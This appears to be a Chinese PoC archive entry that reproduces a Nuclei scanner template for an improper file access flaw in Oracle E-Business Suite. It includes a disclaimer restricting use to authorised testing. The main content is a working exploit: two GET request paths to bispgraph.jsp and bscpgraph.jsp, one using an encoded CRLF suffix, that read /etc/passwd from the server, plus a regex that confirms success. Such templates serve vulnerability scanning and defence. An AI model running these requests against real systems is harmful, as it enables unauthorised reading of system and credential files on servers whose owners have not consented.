---
title: 'oracle-ebs-bispgrapgh-file-read: Oracle eBusiness Suite - Improper File Access'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: oracle-ebs-bispgrapgh-file-read
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/oracle/oracle-ebs-bispgraph-file-access.yaml
biupoc_url: https://poc.biu.life/ti/_u9_64DUpdugHxAAMuH69FVa0lp3l9YXWFuaytipMDN5bvZkD1gOn5o4ncGi4kBrmCzanSu-6O2weYfj5bW9KqQyLUlG8rAZ2ypXWPtp4RkGCFPUyt8KqE--TXFbQuc
references:
- https://stack.chaitin.com/poc/detail/850
- https://github.com/jaeles-project/jaeles-signatures/blob/master/common/oracle-ebs-lfi.yaml
- https://the-infosec.com/2020/09/10/oracle-ebs-bispgraph-file-access/
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei/issues/299
- https://wiki.hackjie.com/2689.html
- https://mygit.osfipin.com/release/79867534
- https://docs.horizon3.ai/knowledge_base/weaknesses/H3-2025-0044/
---

# oracle-ebs-bispgrapgh-file-read: Oracle eBusiness Suite - Improper File Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_u9_64DUpdugHxAAMuH69FVa0lp3l9YXWFuaytipMDN5bvZkD1gOn5o4ncGi4kBrmCzanSu-6O2weYfj5bW9KqQyLUlG8rAZ2ypXWPtp4RkGCFPUyt8KqE--TXFbQuc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：oracle-ebs-bispgrapgh-file-read
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Oracle eBusiness Suite is susceptible to improper file access vulnerabilities via bispgrapgh. Be aware this product is no longer supported with patches or security fixes.

## PoC

```yaml
id: oracle-ebs-bispgrapgh-file-read

info:
  name: Oracle eBusiness Suite - Improper File Access
  author: emenalf,tirtha_mandal,thomas_from_offensity
  severity: critical
  description: |
    Oracle eBusiness Suite is susceptible to improper file access vulnerabilities via bispgrapgh. Be aware this product is no longer supported with patches or security fixes.
  reference:
    - https://www.blackhat.com/docs/us-16/materials/us-16-Litchfield-Hackproofing-Oracle-eBusiness-Suite-wp-4.pdf
    - http://www.davidlitchfield.com/AssessingOraclee-BusinessSuite11i.pdf
  metadata:
    max-request: 2
  tags: oracle,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/OA_HTML/bispgraph.jsp%0D%0A.js?ifn=passwd&ifl=/etc/"
      - "{{BaseURL}}/OA_HTML/jsp/bsc/bscpgraph.jsp?ifl=/etc/&ifn=passwd"

    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"
# digest: 4a0a00473045022100afeb14dbdbd3b66a40fd6cf8cee10f9d83a5dd6feb47c83d0e5ca473d61fb88c0220110fb34f8e455657c6c04f4d48516d66c69d154ccb47bec32f6f50712da16cab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oracle-ebs-bispgrapgh-file-read-oracle-ebusiness-suite-improper-file-access.yaml`](../../pocs/2025/2025_oracle-ebs-bispgrapgh-file-read-oracle-ebusiness-suite-improper-file-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/oracle/oracle-ebs-bispgraph-file-access.yaml
- https://stack.chaitin.com/poc/detail/850
- https://github.com/jaeles-project/jaeles-signatures/blob/master/common/oracle-ebs-lfi.yaml
- https://the-infosec.com/2020/09/10/oracle-ebs-bispgraph-file-access/
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei/issues/299
- https://wiki.hackjie.com/2689.html
- https://mygit.osfipin.com/release/79867534
- https://docs.horizon3.ai/knowledge_base/weaknesses/H3-2025-0044/
